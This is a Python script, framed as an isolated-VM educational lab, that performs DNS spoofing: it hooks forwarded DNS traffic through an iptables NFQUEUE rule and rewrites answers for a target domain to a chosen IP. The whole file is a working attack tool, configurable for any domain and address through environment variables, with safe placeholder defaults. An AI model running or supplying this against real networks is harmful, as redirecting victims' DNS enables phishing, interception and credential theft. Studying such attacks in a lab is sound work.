"""
⚠️  FOR EDUCATIONAL USE ONLY — ISOLATED VM LAB
DNS spoofing demonstration for academic purposes.
Use only in an isolated Virtual Machine environment (Host-Only network).
Deploying this against real networks is illegal.

Requires iptables rule before running:
    sudo iptables -I FORWARD -p udp --dport 53 -j NFQUEUE --queue-num 0
After exit, flush with:
    sudo iptables --flush
"""

import os
import netfilterqueue
import scapy.all as scapy

QUEUE_NUM = 0
# ⚠️ Configure via environment variables — no hardcoded real IPs/domains
SPOOF_IP = os.environ.get("SPOOF_IP", "127.0.0.1")
TARGET_DOMAIN = os.environ.get("TARGET_DOMAIN", "example.lab")


def process_packet(packet):
    try:
        scapy_packet = scapy.IP(packet.get_payload())

        # Only touch DNS responses that contain an answer record
        if not scapy_packet.haslayer(scapy.DNSRR):
            packet.accept()
            return

        if not scapy_packet.haslayer(scapy.DNSQR):
            packet.accept()
            return

        qname = scapy_packet[scapy.DNSQR].qname
        qname_str = qname.decode(errors="ignore").rstrip(".")

        # Exact-match only (prevents matching subdomains like evil.example.lab)
        if qname_str == TARGET_DOMAIN:
            print(f"[+] Spoofing DNS for: {qname_str} -> {SPOOF_IP}")

            answer = scapy.DNSRR(rrname=qname, rdata=SPOOF_IP)
            scapy_packet[scapy.DNS].an = answer
            scapy_packet[scapy.DNS].ancount = 1

            # Let Scapy recompute lengths & checksums
            del scapy_packet[scapy.IP].len
            del scapy_packet[scapy.IP].chksum
            del scapy_packet[scapy.UDP].len
            del scapy_packet[scapy.UDP].chksum

            packet.set_payload(bytes(scapy_packet))

    except Exception as e:
        print(f"[-] Error: {e}")

    packet.accept()


def main():
    print(f"[*] Binding to NFQUEUE #{QUEUE_NUM}...")
    print(f"[*] Target domain: {TARGET_DOMAIN}")
    print(f"[*] Spoof IP:      {SPOOF_IP}")
    print("[*] Make sure iptables rule is set:")
    print(f"    sudo iptables -I FORWARD -p udp --dport 53 -j NFQUEUE --queue-num {QUEUE_NUM}")
    print("[*] Press Ctrl+C to stop.\n")

    queue = netfilterqueue.NetfilterQueue()
    queue.bind(QUEUE_NUM, process_packet)

    try:
        queue.run()
    except KeyboardInterrupt:
        print("\n[!] Exiting...")
    finally:
        queue.unbind()
        print("[+] Queue unbound. Remember to flush iptables:")
        print("    sudo iptables --flush")


if __name__ == "__main__":
    main()